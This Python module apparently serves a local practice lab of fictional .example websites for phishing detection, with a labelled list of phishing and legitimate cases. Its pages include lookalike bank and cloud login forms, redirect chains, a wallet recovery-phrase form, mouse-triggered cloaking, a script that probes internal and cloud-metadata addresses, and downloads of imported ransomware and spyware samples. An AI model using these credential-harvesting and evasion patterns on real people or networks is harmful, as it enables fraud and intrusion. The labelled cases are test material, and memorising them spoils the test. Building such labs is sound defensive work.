"""Harmless practice websites, all served from this computer.

Every name ends in .example, which can never be registered, and every company is
fictional. The "phishing" pages save nothing: a submitted password is discarded.
"""
import threading
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

from .samples import RANSOM, SPY

STYLE = """<meta charset=utf-8><meta name=viewport content="width=device-width">
<style>body{margin:0;font:17px/1.5 system-ui,sans-serif;color:#1d2a35;background:%s}
header{background:%s;color:#fff;padding:18px 40px;font-weight:700;font-size:22px}
main{max-width:430px;margin:48px auto;background:#fff;padding:32px;border-radius:8px}
input,button{display:block;width:100%%;box-sizing:border-box;font:inherit;padding:11px;margin:8px 0 16px;border:1px solid #9aa8b3;border-radius:5px}
button{background:%s;color:#fff;border:0;font-weight:600}</style>"""


def page(brand, color, body, title=None, script=""):
    return (f"<!doctype html><title>{title or brand}</title>" + STYLE % ("#eef1f4", color, color)
            + f"<header>{brand}</header><main>{body}</main>" + (f"<script>{script}</script>" if script else ""))


def login(brand, color, heading, action="/login", note=""):
    return page(brand, color, f"<h2>{heading}</h2><p>{note}</p><form method=post action='{action}'>"
                "<label>Email<input type=email name=user></label>"
                "<label>Password<input type=password name=pw></label><button>Sign in</button></form>",
                f"Sign in - {brand}")


NAVY, TEAL, PLUM, GREY = "#123a63", "#0b6b61", "#5b2a6e", "#44515c"
GO = "302"

# (host, path): HTML, or (GO, destination), or (file name, bytes)
PAGES = {
    # ---- phishing ----
    ("northbank-secure.example", "/review"): login("Northbank", NAVY, "Confirm it's you", note="We noticed a new sign-in to your account."),
    ("northbank-secure.example", "/login"): (GO, "http://www.northbank.example/"),
    ("short.example", "/p8x2"): (GO, "http://click.parceltrack.example/r"),
    ("click.parceltrack.example", "/r"): (GO, "http://cloud0ffice.example/open"),
    ("cloud0ffice.example", "/open"): login("CloudOffice", TEAL, "Sign in to view the file"),
    ("cloud0ffice.example", "/login"): (GO, "http://cloudoffice.example/"),
    ("files-brightpath.example", "/dec"): page("BrightPath Supply", GREY, "<h2>December figures</h2><p>Opening your document...</p>", script="setTimeout(()=>location.href='http://documents-viewer.example/view',3000)"),
    ("documents-viewer.example", "/view"): login("CloudOffice", TEAL, "Your session has expired", note="Sign in again to open December figures."),
    ("documents-viewer.example", "/login"): (GO, "http://cloudoffice.example/"),
    ("voicemail-portal.example", "/play"): page("Voice Portal", GREY, "<h2>New voicemail (0:47)</h2><p>Your player is downloading.</p>", script="setTimeout(()=>location.href='/player',600)"),
    ("voicemail-portal.example", "/player"): ("voicemail_player.run", RANSOM.encode()),
    ("invoice-center.example", "/view"): page("Invoice Center", NAVY, "<h2>Invoice 20418</h2><p>Your secure viewer is downloading.</p>", script="setTimeout(()=>location.href='/viewer',600)"),
    ("invoice-center.example", "/viewer"): ("invoice_viewer.run", SPY.encode()),
    ("walletcare.example", "/validate"): page("WalletCare", PLUM, "<h2>Validate your wallet</h2><p>Enter your 12-word recovery phrase to keep access.</p><form method=post action='/done'><input name=phrase placeholder='word word word ...'><button>Validate</button></form>"),
    ("team-survey.example", "/s"): page("Team survey", GREY, "<h2>Thanks for taking part</h2><p>Loading questions...</p>", script="for(const u of ['http://192.168.1.1/','http://169.254.169.254/latest/meta-data/'])fetch(u,{mode:'no-cors'}).catch(()=>{})"),
    ("cornerbakery.example", "/wp/portal"): login("Mail portal", GREY, "Your mailbox is full", "http://collect.dropform.example/in", "Sign in to keep receiving mail."),
    ("collect.dropform.example", "/in"): page("Mail portal", GREY, "<h2>Thank you</h2><p>Your mailbox has been restored.</p>"),
    # Waits for a mouse before showing the fake login. The sandbox has none, so this is a known miss.
    ("harvest-market.example", "/offer"): page("Harvest Market", TEAL, "<h2>Winter vegetables</h2><p>Fresh boxes delivered every Thursday.</p>", script="addEventListener('mousemove',()=>location.href='http://northbank-secure.example/review',{once:true})"),
    # ---- legitimate ----
    ("www.northbank.example", "/"): login("Northbank", NAVY, "Sign in to online banking"),
    ("www.northbank.example", "/login"): login("Northbank", NAVY, "Sign in to online banking", note="Incorrect email or password."),
    ("cloudoffice.example", "/open"): login("CloudOffice", TEAL, "Sign in to open Budget v3"),
    ("cloudoffice.example", "/login"): login("CloudOffice", TEAL, "Sign in to open Budget v3", note="Incorrect email or password."),
    ("cloudoffice.example", "/"): page("CloudOffice", TEAL, "<h2>Files for teams</h2><p>Store, share and edit together.</p>"),
    ("click.mailroute.example", "/r"): (GO, "http://paymentsweekly.example/trends"),
    ("paymentsweekly.example", "/trends"): page("Payments Weekly", PLUM, "<h2>Five trends in card fraud</h2><p>Account takeover is rising. Northbank and PayLane shared what they are seeing.</p>"),
    ("lakesidebooks.example", "/account"): login("Lakeside Books", TEAL, "Sign in to your account", "http://auth.idhub.example/login"),
    ("auth.idhub.example", "/login"): login("Lakeside Books", TEAL, "Sign in to your account", "http://auth.idhub.example/login", "Incorrect email or password."),
    ("swiftparcel.example", "/t"): page("Swiftparcel", NAVY, "<h2>Delivered</h2><p>Left with reception at 11:42 am.</p>"),
    ("fpforum.example", "/agenda"): page("Fraud Prevention Forum", GREY, "<h2>January forum</h2><p>Doors open at 9 am.</p>"),
    ("clarkeprint.example", "/price-list"): ("price-list.pdf", b"%PDF-1.4\n% harmless sample\n"),
}

CASES = [  # name, link, is it phishing?, what it shows
    ("Fake bank login", "http://northbank-secure.example/review", True, "A copied login page on a lookalike domain. It accepts any password."),
    ("Hidden behind three sites", "http://short.example/p8x2", True, "A short link that passes through a tracker to a fake file-sharing login."),
    ("Delayed switch", "http://files-brightpath.example/dec", True, "Looks like a supplier's document, then moves to a fake login 3 seconds later."),
    ("Ransomware in a voicemail", "http://voicemail-portal.example/play", True, "A voicemail page that downloads a program. Opened, it locks every document it finds."),
    ("Spyware in an invoice", "http://invoice-center.example/view", True, "An invoice page that downloads a program. Opened, it hunts for saved logins and tries to spread."),
    ("Wallet recovery phrase", "http://walletcare.example/validate", True, "A form that asks for the words that control a crypto wallet."),
    ("Attack on the internal network", "http://team-survey.example/s", True, "A plain survey page that quietly probes internal addresses."),
    ("Hacked small business", "http://cornerbakery.example/wp/portal", True, "A genuine site hosting a fake mail login that sends passwords elsewhere."),
    ("Hides until the mouse moves", "http://harvest-market.example/offer", True, "Shows a harmless shop until it detects a real person."),
    ("Real bank login", "http://www.northbank.example/", False, "The bank's own login page. It rejects the made-up password."),
    ("Real file-sharing login", "http://cloudoffice.example/open", False, "The service's own sign-in page."),
    ("Newsletter with a tracker", "http://click.mailroute.example/r", False, "An ordinary article reached through a click tracker."),
    ("Shop with outside sign-in", "http://lakesidebooks.example/account", False, "A shop whose sign-in is run by another company."),
    ("Parcel tracking", "http://swiftparcel.example/t", False, "A delivery status page."),
    ("Event page", "http://fpforum.example/agenda", False, "A conference agenda."),
    ("PDF price list", "http://clarkeprint.example/price-list", False, "A supplier's PDF that downloads when opened."),
]


class Handler(BaseHTTPRequestHandler):
    def _reply(self):
        length = int(self.headers.get("Content-Length") or 0)
        self.rfile.read(length)  # read and forget
        host = (self.headers.get("Host") or "").split(":")[0].lower()
        path = self.path.split("?")[0]
        answer = PAGES.get((host, path))
        if answer is None:
            self.send_response(404)
            self.send_header("Content-Length", "0")
            self.end_headers()
            return
        if isinstance(answer, tuple) and answer[0] == GO:
            self.send_response(302)
            self.send_header("Location", answer[1])
            self.send_header("Content-Length", "0")
            self.end_headers()
            return
        self.send_response(200)
        if isinstance(answer, tuple):
            name, body = answer
            self.send_header("Content-Type", "application/octet-stream")
            self.send_header("Content-Disposition", f'attachment; filename="{name}"')
        else:
            body = answer.encode()
            self.send_header("Content-Type", "text/html; charset=utf-8")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    do_GET = do_POST = _reply

    def log_message(self, *args):
        pass


def start():
    """Serve the lab on a free local port. Returns (server, lab setting for the sandbox)."""
    server = ThreadingHTTPServer(("127.0.0.1", 0), Handler)
    threading.Thread(target=server.serve_forever, daemon=True).start()
    return server, (".example", server.server_port)
